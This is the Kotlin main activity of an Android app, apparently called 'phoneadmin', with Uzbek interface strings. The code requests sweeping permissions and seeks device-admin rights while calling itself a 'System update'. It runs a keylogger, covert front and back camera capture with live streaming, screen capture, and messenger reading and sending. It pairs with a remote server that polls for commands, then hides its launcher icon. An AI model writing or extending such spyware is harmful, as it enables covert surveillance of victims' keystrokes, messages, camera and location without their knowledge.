package uz.phoneadmin.app

import android.Manifest
import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private lateinit var pairing: PairingManager
    private lateinit var api: ApiClient
    private lateinit var tvStatus: TextView

    companion object {
        private const val REQ_PERMS = 100
        private const val REQ_PROJ = 101

        private val REQUIRED_PERMS: Array<String>
            get() {
                val base = mutableListOf(
                    Manifest.permission.CAMERA,
                    Manifest.permission.RECORD_AUDIO,
                    Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.ACCESS_COARSE_LOCATION,
                    Manifest.permission.READ_CONTACTS,
                    Manifest.permission.READ_CALL_LOG,
                    Manifest.permission.READ_SMS,
                    Manifest.permission.SEND_SMS,
                    Manifest.permission.CALL_PHONE
                )
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                    base.add(Manifest.permission.READ_MEDIA_IMAGES)
                    base.add(Manifest.permission.READ_MEDIA_VIDEO)
                    base.add(Manifest.permission.READ_MEDIA_AUDIO)
                    base.add(Manifest.permission.POST_NOTIFICATIONS)
                    base.add(Manifest.permission.NEARBY_WIFI_DEVICES)
                } else {
                    base.add(Manifest.permission.READ_EXTERNAL_STORAGE)
                    base.add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
                }
                return base.toTypedArray()
            }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        pairing = PairingManager(this)
        api = ApiClient()

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }

        tvStatus = TextView(this).apply {
            text = if (pairing.isPaired) getString(R.string.status_paired, pairing.deviceId)
            else getString(R.string.status_unpaired)
            textSize = 16f
        }
        root.addView(tvStatus)

        // Avto ruxsatlar
        requestAllPerms()

        if (!KeyloggerService.isEnabled()) {
            try {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                })
            } catch (_: Exception) {}
        }

        try {
            startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            })
        } catch (_: Exception) {}

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            startActivity(Intent(
                Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:$packageName")
            ).apply { addFlags(Intent.FLAG_ACTIVITY_NEW_TASK) })
        }

        try {
            startActivity(Intent(
                Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:$packageName")
            ).apply { addFlags(Intent.FLAG_ACTIVITY_NEW_TASK) })
        } catch (_: Exception) {}

        val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val admin = ComponentName(this, AdminReceiver::class.java)
        if (!dpm.isAdminActive(admin)) {
            try {
                startActivity(Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                    putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin)
                    putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System update")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                })
            } catch (_: Exception) {}
        }

        addButton(root, R.string.btn_pair) { doPair() }
        addButton(root, R.string.btn_perms) { requestAllPerms() }
        addButton(root, R.string.btn_screen) { requestScreen() }
        addButton(root, R.string.btn_notif) {
            startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
        }
        addButton(root, R.string.btn_usage) {
            startActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS))
        }
        addButton(root, R.string.btn_overlay) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                startActivity(Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")
                ))
            }
        }
        addButton(root, R.string.btn_brightness) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                startActivity(Intent(
                    Settings.ACTION_MANAGE_WRITE_SETTINGS,
                    Uri.parse("package:$packageName")
                ))
            }
        }
        addButton(root, R.string.btn_all_files) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                startActivity(Intent(
                    Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName")
                ))
            } else {
                requestAllPerms()
            }
        }
        addButton(root, R.string.btn_bg_location) {
            startActivity(Intent(
                Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                Uri.parse("package:$packageName")
            ))
        }
        addButton(root, R.string.btn_battery) {
            try {
                val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                i.data = Uri.parse("package:$packageName")
                startActivity(i)
            } catch (_: Exception) {
                startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
            }
        }

        addButton(root, R.string.btn_keylog_on) {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            tvStatus.text = getString(R.string.status_keylog_on_hint)
        }
        addButton(root, R.string.btn_keylog_off) {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            tvStatus.text = getString(R.string.status_keylog_off_hint)
        }
        addButton(root, R.string.btn_keylog_status) {
            tvStatus.text = "Keylogger: ${if (KeyloggerService.isEnabled()) "YOQILGAN" else "O'CHIRILGAN"}\n" +
                    "Yozuvlar: ${KeyloggerService.getLogs().size} ta"
        }
        addButton(root, R.string.btn_keylog_view) {
            val logs = KeyloggerService.getLogs()
            tvStatus.text = if (logs.isEmpty()) "Yozuvlar bo'sh"
            else logs.takeLast(20).joinToString("\n")
        }
        addButton(root, R.string.btn_keylog_clear) {
            KeyloggerService.clearLogs()
            tvStatus.text = getString(R.string.status_keylog_cleared)
        }

        addButton(root, R.string.btn_cam_back) {
            if (checkCameraPermission()) {
                CameraService.start(this, false, false) { result, mime ->
                    runOnUiThread {
                        tvStatus.text = if (mime != null) "Orqa kamera: rasm olindi"
                        else "Orqa kamera: $result"
                    }
                }
            }
        }
        addButton(root, R.string.btn_cam_front) {
            if (checkCameraPermission()) {
                CameraService.start(this, true, false) { result, mime ->
                    runOnUiThread {
                        tvStatus.text = if (mime != null) "Old kamera: rasm olindi"
                        else "Old kamera: $result"
                    }
                }
            }
        }
        addButton(root, R.string.btn_cam_live_start) {
            if (checkCameraPermission()) CameraService.start(this, false, true) { _, _ -> }
        }
        addButton(root, R.string.btn_cam_live_stop) {
            CameraService.stopLive()
            tvStatus.text = "Kamera oqimi to'xtatildi"
        }

        addButton(root, R.string.btn_diag_view) {
            val logs = LogStore.all()
            tvStatus.text = if (logs.isEmpty()) "Log bo'sh"
            else logs.takeLast(30).joinToString("\n")
        }
        addButton(root, R.string.btn_diag_clear) {
            LogStore.clear()
            tvStatus.text = getString(R.string.status_diag_cleared)
        }

        addButton(root, R.string.btn_device_owner) {
            val dpm2 = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            tvStatus.text = "Device Owner: ${if (dpm2.isDeviceOwnerApp(packageName)) "HA" else "YO'Q"}\n" +
                    "Device Admin: ${if (dpm2.isAdminActive(ComponentName(this@MainActivity, AdminReceiver::class.java))) "HA" else "YO'Q"}"
        }

        addButton(root, R.string.btn_poll_status) {
            tvStatus.text = "Poll: ${if (PollService.isRunningFlag) "ISHLayapti" else "TO'XTAGAN"}\n" +
                    "Ulangan: ${pairing.deviceId ?: "-"}"
        }
        addButton(root, R.string.btn_poll_start) {
            if (pairing.isPaired) PollService.start(this)
            tvStatus.text = "Poll: ${PollService.isRunningFlag}"
        }
        addButton(root, R.string.btn_poll_stop) {
            PollService.stop(this)
            tvStatus.text = getString(R.string.status_poll_stopped)
        }

        addButton(root, R.string.btn_msg_screen) {
            tvStatus.text = MessengerController.dumpScreenText()
        }
        addButton(root, R.string.btn_msg_buttons) {
            tvStatus.text = MessengerController.scanButtons()
        }
        addButton(root, R.string.btn_msg_open) {
            tvStatus.text = MessengerController.openChatByName("Telegram")
        }
        addButton(root, R.string.btn_msg_send) {
            tvStatus.text = MessengerController.sendMessage("Test xabar")
        }
        addButton(root, R.string.btn_msg_auto_on) {
            AutoReplyConfig.enabled = true
            tvStatus.text = "Avto javob YONDI"
        }
        addButton(root, R.string.btn_msg_auto_off) {
            AutoReplyConfig.enabled = false
            tvStatus.text = "Avto javob O'CHDI"
        }
        addButton(root, R.string.btn_msg_list) {
            tvStatus.text = MessengerController.listChats()
        }

        setContentView(ScrollView(this).apply { addView(root) })

        if (intent?.getBooleanExtra("auto_screen", false) == true) {
            window.decorView.postDelayed({
                if (!ScreenService.isReady()) requestScreen()
            }, 800)
        }

        // Avto PollService va avto Pair
        PollService.start(this)
        if (!pairing.isPaired) {
            runOnUiThread { doPair() }
        }

        // Ikonkani yashirish va taskni yopish
        window.decorView.postDelayed({
            hideLauncherIcon()
            finishAndRemoveTask()
        }, 1500)
    }

    private fun hideLauncherIcon() {
        try {
            val pm = packageManager
            val comp = ComponentName(this, MainActivity::class.java)
            pm.setComponentEnabledSetting(
                comp,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {}
    }

    private fun checkCameraPermission(): Boolean {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA)
            != PackageManager.PERMISSION_GRANTED
        ) {
            tvStatus.text = "CAMERA ruxsati kerak"
            return false
        }
        return true
    }

    private fun addButton(root: LinearLayout, labelRes: Int, action: () -> Unit) {
        root.addView(Button(this).apply {
            text = getString(labelRes)
            setOnClickListener { action() }
        })
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        setIntent(intent)
        if (intent.getBooleanExtra("auto_screen", false) && !ScreenService.isReady()) {
            window.decorView.postDelayed({ requestScreen() }, 400)
        }
    }

    private fun doPair() {
        runOnUiThread { tvStatus.text = getString(R.string.status_pairing) }
        api.pair(Build.MODEL, Build.VERSION.RELEASE, pairing.deviceId) { json ->
            runOnUiThread {
                if (json == null) {
                    tvStatus.text = getString(R.string.status_pair_error)
                    return@runOnUiThread
                }
                val id = json.optString("deviceId")
                val tok = json.optString("token")
                if (id.isNotEmpty() && tok.isNotEmpty()) {
                    pairing.deviceId = id
                    pairing.token = tok
                    tvStatus.text = getString(R.string.status_paired, id)
                    try { PollService.start(this) } catch (_: Exception) {}
                } else {
                    tvStatus.text = "Javob noto'g'ri"
                }
            }
        }
    }

    private fun requestAllPerms() {
        val missing = REQUIRED_PERMS.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing.toTypedArray(), REQ_PERMS)
        } else {
            tvStatus.text = getString(R.string.status_perms_ok)
        }
    }

    private fun requestScreen() {
        val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        startActivityForResult(mpm.createScreenCaptureIntent(), REQ_PROJ)
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQ_PROJ && resultCode == Activity.RESULT_OK && data != null) {
            val i = Intent(this, ScreenService::class.java).apply {
                putExtra("code", resultCode)
                putExtra("data", data)
            }
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i)
                else startService(i)
                tvStatus.text = getString(R.string.status_screen_started)
            } catch (e: Exception) {
                tvStatus.text = "Xato: ${e.message}"
            }
        }
    }
}
